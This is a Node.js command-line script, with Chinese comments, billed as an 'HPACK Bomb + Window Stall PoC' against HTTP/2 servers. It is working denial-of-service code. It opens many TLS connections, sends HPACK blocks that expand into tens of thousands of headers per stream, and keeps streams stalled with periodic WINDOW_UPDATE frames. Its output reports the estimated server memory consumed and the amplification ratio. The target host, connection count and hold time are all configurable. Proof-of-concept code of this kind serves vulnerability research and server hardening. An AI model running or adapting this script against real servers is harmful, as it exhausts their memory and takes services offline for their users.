#!/usr/bin/env node
const tls = require('tls');
const { Buffer } = require('buffer');
const { argv, exit } = require('process');

/**
 * HTTP/2 客户端连接前言（client connection preface）。
 */
const H2_PREFACE = Buffer.from('PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n', 'ascii');

/**
 * HTTP/2 帧类型常量。
 */
const FRAME_DATA = 0x0;
const FRAME_HEADERS = 0x1;
const FRAME_SETTINGS = 0x4;
const FRAME_PING = 0x6;
const FRAME_GOAWAY = 0x7;
const FRAME_WINDOW_UPDATE = 0x8;
const FRAME_CONTINUATION = 0x9;

/**
 * HTTP/2 帧 flags 常量。
 */
const FLAG_END_STREAM = 0x1;
const FLAG_END_HEADERS = 0x4;
const FLAG_ACK = 0x1;

/**
 * SETTINGS 参数标识符。
 */
const SETTINGS_ENABLE_PUSH = 0x2;
const SETTINGS_INITIAL_WINDOW_SIZE = 0x4;

/**
 * 默认最大帧负载大小。
 */
const MAX_FRAME_SIZE = 16384;

/**
 * 从组件构建一个原始 HTTP/2 帧。
 *
 * @param {number} ftype - HTTP/2 帧类型。
 * @param {number} flags - 帧 flags 字节。
 * @param {number} streamId - 流标识符（31 位）。
 * @param {Buffer} payload - 帧负载字节。
 * @returns {Buffer} 包含 9 字节头部和负载的完整帧。
 */
function frame(ftype, flags, streamId, payload) {
  const length = Buffer.allocUnsafe(3);
  length.writeUIntBE(payload.length, 0, 3);
  const hdr = Buffer.allocUnsafe(9);
  length.copy(hdr, 0);
  hdr.writeUInt8(ftype, 3);
  hdr.writeUInt8(flags, 4);
  hdr.writeUInt32BE(streamId & 0x7fffffff, 5);
  return Buffer.concat([hdr, payload]);
}

/**
 * 创建一个 HTTP/2 SETTINGS 帧。
 *
 * 如果 ack 为 true，则返回一个空负载的 SETTINGS ACK 帧。
 * 否则将每个 [id, value] 对编码成 6 字节格式。
 */
function settingsFrame(params, ack = false) {
  if (ack) {
    return frame(FRAME_SETTINGS, FLAG_ACK, 0, Buffer.alloc(0));
  }
  const payload = Buffer.allocUnsafe(params.length * 6);
  params.forEach(([id, value], idx) => {
    payload.writeUInt16BE(id, idx * 6);
    payload.writeUInt32BE(value, idx * 6 + 2);
  });
  return frame(FRAME_SETTINGS, 0, 0, payload);
}

/**
 * 创建一个用于连接或流流控的 WINDOW_UPDATE 帧。
 *
 * @param {number} streamId - 流 ID，0 表示连接级别更新。
 * @param {number} increment - 窗口增量值。
 */
function windowUpdateFrame(streamId, increment) {
  const payload = Buffer.allocUnsafe(4);
  payload.writeUInt32BE(increment, 0);
  return frame(FRAME_WINDOW_UPDATE, 0, streamId, payload);
}

/**
 * 创建一个 HTTP/2 PING ACK 帧，用于回应 ping。
 *
 * @param {Buffer} opaqueData - 8 字节的 opaque ping 数据。
 */
function pingAckFrame(opaqueData) {
  return frame(FRAME_PING, FLAG_ACK, 0, opaqueData);
}

/**
 * 将原始 HTTP/2 字节解析为帧对象。
 *
 * 返回完整帧记录和剩余不完整数据。
 */
function parseFrames(buffer) {
  const frames = [];
  let offset = 0;

  while (buffer.length - offset >= 9) {
    const length = buffer.readUIntBE(offset, 3);
    if (buffer.length - offset < 9 + length) {
      break;
    }
    const ftype = buffer.readUInt8(offset + 3);
    const flags = buffer.readUInt8(offset + 4);
    const streamId = buffer.readUInt32BE(offset + 5) & 0x7fffffff;
    const payload = buffer.slice(offset + 9, offset + 9 + length);
    frames.push({ ftype, flags, streamId, payload });
    offset += 9 + length;
  }

  return { frames, remainder: buffer.slice(offset) };
}

/**
 * 构造每个流使用的恶意 HPACK bomb 头块。
 *
 * 它创建一个小型编码块，反复引用之前的头部，
 * 强制服务器在 HPACK 解码时展开大量逻辑头部。
 */
function buildHpackBomb(numHeaders) {
  const block = [];
  block.push(0x80 | 2);
  block.push(0x80 | 4);
  block.push(0x80 | 6);
  block.push(0x41);
  block.push(0x01);
  block.push('x'.charCodeAt(0));
  block.push(0x40);
  block.push(0x01);
  block.push('a'.charCodeAt(0));
  block.push(0x00);

  const refs = Math.max(0, numHeaders - 5);
  for (let i = 0; i < refs; i += 1) {
    block.push(0xbe);
  }

  return Buffer.from(block);
}

/**
 * 将大型 HPACK 头块拆分为 HTTP/2 HEADERS + CONTINUATION 帧。
 *
 * 第一段作为 HEADERS 发送，剩余数据作为 CONTINUATION 发送。
 */
function splitIntoFrames(streamId, headerBlock, maxPayload = MAX_FRAME_SIZE) {
  const frames = [];
  let offset = 0;
  let first = true;

  while (offset < headerBlock.length) {
    const end = Math.min(offset + maxPayload, headerBlock.length);
    const chunk = headerBlock.slice(offset, end);
    const isLast = end >= headerBlock.length;
    if (first) {
      let flags = FLAG_END_STREAM;
      if (isLast) flags |= FLAG_END_HEADERS;
      frames.push(frame(FRAME_HEADERS, flags, streamId, chunk));
      first = false;
    } else {
      const flags = isLast ? FLAG_END_HEADERS : 0;
      frames.push(frame(FRAME_CONTINUATION, flags, streamId, chunk));
    }
    offset = end;
  }

  return frames;
}

/**
 * 简单的休眠辅助函数，用于滴灌循环。
 */
function sleep(ms) {
  return new Promise(resolve => setTimeout(resolve, ms));
}

/**
 * 表示一个单独的 TLS + HTTP/2 攻击连接。
 *
 * 每个实例打开 socket，完成 H2 握手，发送 HPACK bomb，
 * 并通过定期 WINDOW_UPDATE 维持连接。
 */
/**
 * 管理一个攻击连接及其 HTTP/2 状态。
 *
 * @param {string} host
 * @param {number} port
 * @param {number} numStreams
 * @param {number} numHeaders
 * @param {number} connId
 * @param {boolean} verbose
 */
class H2Attack {
  constructor(host, port, numStreams, numHeaders, connId = 0, verbose = false) {
    this.host = host;
    this.port = port;
    this.numStreams = numStreams;
    this.numHeaders = numHeaders;
    this.connId = connId;
    this.verbose = verbose;
    this.socket = null;
    this.streamIds = [];
    this.active = false;
    this.buffer = Buffer.alloc(0);
    this.gotSettings = false;
    this.closed = false;
  }

  log(message) {
    if (this.verbose) {
      console.log(`  [conn ${this.connId}] ${message}`);
    }
  }

  /**
   * 建立 TLS 连接并验证 ALPN 是否协商到 HTTP/2。
   */
  connect() {
    return new Promise((resolve, reject) => {
      const socket = tls.connect({
        host: this.host,
        port: this.port,
        servername: this.host,
        rejectUnauthorized: false,
        ALPNProtocols: ['h2'],
      }, () => {
        if (socket.alpnProtocol !== 'h2') {
          reject(new Error(`ALPN negotiated '${socket.alpnProtocol}', expected 'h2'`));
          return;
        }
        this.log('TLS + h2 connected');
        resolve();
      });

      socket.setNoDelay(true);
      socket.on('data', data => this.onData(data));
      socket.on('error', err => {
        this.log(`socket error: ${err.message}`);
        this.active = false;
      });
      socket.on('close', () => {
        this.log('socket closed');
        this.active = false;
        this.closed = true;
      });

      this.socket = socket;
    });
  }

  /**
   * 执行最小 HTTP/2 客户端握手。
   *
   * 发送连接前言，禁用 push，将初始窗口大小设为 0，
   * 等待服务器 SETTINGS 帧，然后发送 SETTINGS ACK。
   */
  async handshake() {
    this.send(H2_PREFACE);
    this.send(settingsFrame([
      [SETTINGS_ENABLE_PUSH, 0],
      [SETTINGS_INITIAL_WINDOW_SIZE, 0],
    ]));

    await this.waitFor(() => this.gotSettings, 2000);
    this.send(settingsFrame([], true));
    this.log('H2 handshake done (INITIAL_WINDOW_SIZE=0)');
  }

  /**
   * 向 TLS socket 写入原始字节。
   */
  send(data) {
    if (!this.socket || this.closed) {
      throw new Error('socket is not connected');
    }
    this.socket.write(data);
  }

  /**
   * 处理来自服务器的 HTTP/2 帧。
   *
   * 响应 PING 并检测 SETTINGS/GOAWAY 消息。
   */
  onData(data) {
    this.buffer = Buffer.concat([this.buffer, data]);
    const { frames, remainder } = parseFrames(this.buffer);
    this.buffer = remainder;

    for (const frameItem of frames) {
      if (frameItem.ftype === FRAME_PING && !(frameItem.flags & FLAG_ACK)) {
        try {
          this.send(pingAckFrame(frameItem.payload));
        } catch (err) {
          this.active = false;
        }
      } else if (frameItem.ftype === FRAME_SETTINGS && !(frameItem.flags & FLAG_ACK)) {
        this.gotSettings = true;
      } else if (frameItem.ftype === FRAME_GOAWAY) {
        this.log('Received GOAWAY from server');
        this.active = false;
      }
    }
  }

  /**
   * 轮询直到条件为真或超时。
   */
  waitFor(predicate, timeoutMs) {
    const start = Date.now();
    return new Promise(resolve => {
      const check = () => {
        if (predicate()) {
          resolve(true);
          return;
        }
        if (Date.now() - start >= timeoutMs) {
          resolve(false);
          return;
        }
        setTimeout(check, 25);
      };
      check();
    });
  }

  /**
   * 构造并发送本连接的所有 HPACK bomb 头部帧。
   *
   * 它创建一系列奇数流 ID，并发送 HEADERS/CONTINUATION 帧。
   */
  async sendBombs() {
    this.log(`Building HPACK bomb: ${this.numHeaders} headers/stream, ${this.numStreams} streams`);
    const hpackBlock = buildHpackBomb(this.numHeaders);
    const wirePerStream = hpackBlock.length;
    this.log(`HPACK block size: ${wirePerStream.toLocaleString()} bytes (${(wirePerStream / 1024).toFixed(1)} KB)`);

    let totalWire = 0;
    for (let i = 0; i < this.numStreams; i += 1) {
      const streamId = 2 * i + 1;
      this.streamIds.push(streamId);
      const rawFrames = splitIntoFrames(streamId, hpackBlock);
      for (const frameData of rawFrames) {
        this.send(frameData);
        totalWire += frameData.length;
      }
    }

    this.log(`Sent ${this.numStreams} streams, total wire: ${(totalWire / 1024 / 1024).toFixed(1)} MB`);
    this.active = true;
    return totalWire;
  }

  /**
   * 通过定期发送 WINDOW_UPDATE 帧维持攻击连接。
   *
   * 这可以保持服务器端流存活，防止资源被清理。
   */
  async holdWithDrip(holdSeconds, dripInterval) {
    this.log(`Holding for ${holdSeconds}s (drip every ${dripInterval}s)`);
    const endTs = Date.now() + holdSeconds * 1000;
    let dripCount = 0;

    while (Date.now() < endTs && this.active) {
      const now = Date.now();
      if (now < endTs) {
        await sleep(Math.min(dripInterval * 1000, endTs - now));
      }
      if (!this.active) break;
      try {
        this.send(windowUpdateFrame(0, 1));
        for (const sid of this.streamIds) {
          this.send(windowUpdateFrame(sid, 1));
        }
        dripCount += 1;
        this.log(`Drip #${dripCount} (${this.streamIds.length} streams)`);
      } catch (err) {
        this.log('Connection lost during drip');
        this.active = false;
        break;
      }
    }

    this.log(`Hold phase ended after ${Math.round((Date.now() - (endTs - holdSeconds * 1000)) / 1000)}s, ${dripCount} drips`);
  }

  close() {
    if (this.socket) {
      this.socket.destroy();
      this.closed = true;
    }
  }
}

/**
 * 解析命令行选项并返回规范化参数对象。
 */
function parseArgs() {
  const args = {
    host: '127.0.0.1',
    port: 443,
    connections: 1,
    streams: 128,
    headers: 32000,
    hold: 120,
    dripInterval: 50,
    verbose: false,
  };

  for (let idx = 2; idx < argv.length; idx += 1) {
    const arg = argv[idx];
    switch (arg) {
      case '--host':
        args.host = argv[++idx];
        break;
      case '--port':
        args.port = Number(argv[++idx]);
        break;
      case '-n':
      case '--connections':
        args.connections = Number(argv[++idx]);
        break;
      case '--streams':
        args.streams = Number(argv[++idx]);
        break;
      case '--headers':
        args.headers = Number(argv[++idx]);
        break;
      case '--hold':
        args.hold = Number(argv[++idx]);
        break;
      case '--drip-interval':
        args.dripInterval = Number(argv[++idx]);
        break;
      case '-v':
      case '--verbose':
        args.verbose = true;
        break;
      case '--help':
      case '-h':
        printHelpAndExit();
        break;
      default:
        console.error(`Unknown argument: ${arg}`);
        printHelpAndExit(1);
    }
  }

  if (args.headers > 32768) {
    console.warn('Warning: headers exceeds default header_limit (32768). Clamping to 32000.');
    args.headers = 32000;
  }

  return args;
}

/**
 * 输出使用说明并退出。
 */
function printHelpAndExit(code = 0) {
  console.log(`Usage: node hpack_bomb.js [options]\n\nOptions:\n  --host <host>           Target host (default: 127.0.0.1)\n  --port <port>           Target port (default: 443)\n  -n, --connections <n>   Number of concurrent connections (default: 1)\n  --streams <n>           Streams per connection (default: 128)\n  --headers <n>           Headers per stream (default: 32000)\n  --hold <s>              Hold time in seconds (default: 120)\n  --drip-interval <s>     Seconds between WINDOW_UPDATE drips (default: 50)\n  -v, --verbose           Verbose per-connection output\n  -h, --help              Show this help message\n\nExamples:\n  node hpack_bomb.js --host 127.0.0.1 --port 443 -n 1\n  node hpack_bomb.js --host 127.0.0.1 --port 443 -n 15\n  node hpack_bomb.js --host 127.0.0.1 --port 443 -n 15 --hold 3600`);
  exit(code);
}

/**
 * 主入口函数。
 *
 * 执行流程：
 *   1. 解析命令行参数。
 *   2. 打印攻击配置与内存估算。
 *   3. 建立多个 TLS+HTTP/2 连接，并完成握手。
 *   4. 在每个连接上发送 HPACK bomb 头部负载。
 *   5. 进入保持阶段，周期性发送 WINDOW_UPDATE 滴灌。
 *   6. 关闭连接并打印汇总结果。
 *
 * 流程图：
 *   parseArgs()
 *        │
 *        ▼
 *   print config
 *        │
 *        ▼
 *   build H2Attack 对象
 *        │
 *        ▼
 *   connect + handshake
 *        │
 *        ├──> 连接失败则退出
 *        │
 *        ▼
 *   sendBombs()
 *        │
 *        ▼
 *   holdWithDrip()
 *        │
 *        ▼
 *   close connections
 *        │
 *        ▼
 *   print summary
 */
async function run() {
  const args = parseArgs();

  console.log('\n' + '='.repeat(70));
  console.log('  HPACK Bomb + Window Stall PoC');
  console.log(`  Target:      ${args.host}:${args.port}`);
  console.log(`  Connections: ${args.connections}`);
  console.log(`  Streams:     ${args.streams} per connection`);
  console.log(`  Headers:     ${args.headers.toLocaleString()} per stream`);
  console.log(`  Hold:        ${args.hold}s (drip every ${args.dripInterval}s)`);
  console.log('' + '='.repeat(70));

  const memPerStream = args.headers * 59 * 1.17;
  const memPerConn = args.streams * memPerStream;
  const memTotal = args.connections * memPerConn;
  const wirePerStream = args.headers;
  const wireTotal = args.connections * args.streams * wirePerStream;

  console.log('\n  Estimated server memory:');
  console.log(`    Per stream:     ${(memPerStream / 1024 / 1024).toFixed(1)} MB`);
  console.log(`    Per connection: ${(memPerConn / 1024 / 1024).toFixed(0)} MB`);
  console.log(`    Total:          ${(memTotal / 1024 / 1024).toFixed(0)} MB (${(memTotal / 1024 / 1024 / 1024).toFixed(1)} GB)`);
  console.log(`    Wire upload:    ${(wireTotal / 1024 / 1024).toFixed(0)} MB`);
  console.log(`    Amplification:  ${(memTotal / wireTotal).toFixed(0)}:1`);
  console.log();

  const connections = [];
  let totalWire = 0;

  const tStart = Date.now();

  console.log(`[*] Phase 1a: Establishing ${args.connections} TLS+H2 connections...`);
  const connectPromises = [];
  for (let i = 0; i < args.connections; i += 1) {
    const conn = new H2Attack(args.host, args.port, args.streams, args.headers, i, args.verbose);
    connections.push(conn);
    connectPromises.push(conn.connect().then(() => conn.handshake()).catch(err => {
      console.error(`    Connection ${i}: CONNECT FAILED — ${err.message}`);
      conn.close();
      return null;
    }));
  }

  const results = await Promise.all(connectPromises);
  const aliveConnections = connections.filter((_, idx) => results[idx] !== null && !connections[idx].closed);
  console.log(`    ${aliveConnections.length}/${args.connections} connections established in ${((Date.now() - tStart) / 1000).toFixed(1)}s`);

  if (!aliveConnections.length) {
    console.error('[!] No connections established. Exiting.');
    return;
  }

  console.log(`[*] Phase 1b: Sending HPACK bombs on all ${aliveConnections.length} connections...`);
  const bombStart = Date.now();
  const bombPromises = aliveConnections.map(async conn => {
    try {
      const wire = await conn.sendBombs();
      totalWire += wire;
      console.log(`    Connection ${conn.connId}: sent ${(wire / 1024 / 1024).toFixed(1)} MB`);
    } catch (err) {
      console.error(`    Connection ${conn.connId}: SEND FAILED — ${err.message}`);
      conn.active = false;
    }
  });

  await Promise.all(bombPromises);
  const bombElapsed = (Date.now() - bombStart) / 1000;
  console.log(`\n[*] Phase 1 complete: ${aliveConnections.length} connections, ${(totalWire / 1024 / 1024).toFixed(1)} MB uploaded in ${bombElapsed.toFixed(1)}s`);
  console.log(`    Upload rate: ${(totalWire / Math.max(bombElapsed, 0.1) / 1024 / 1024).toFixed(1)} MB/s`);

  console.log(`[*] Phase 2: Holding server memory for ${args.hold}s (drip every ${args.dripInterval}s)...`);
  console.log('    Press Ctrl+C to stop early.\n');

  const holdPromises = aliveConnections.map(conn => conn.holdWithDrip(args.hold, args.dripInterval));
  try {
    await Promise.all(holdPromises);
  } catch (err) {
    // 不应该发生，继续执行。
  }

  const activeCount = aliveConnections.filter(conn => conn.active).length;
  console.log(`\n[*] Done. Total time: ${Math.round((Date.now() - tStart) / 1000)}s`);
  console.log(`    Connections still active: ${activeCount}/${aliveConnections.length}`);
  console.log(`    Total wire uploaded: ${(totalWire / 1024 / 1024).toFixed(1)} MB`);

  aliveConnections.forEach(conn => conn.close());
}

run().catch(err => {
  console.error(err);
  exit(1);
});
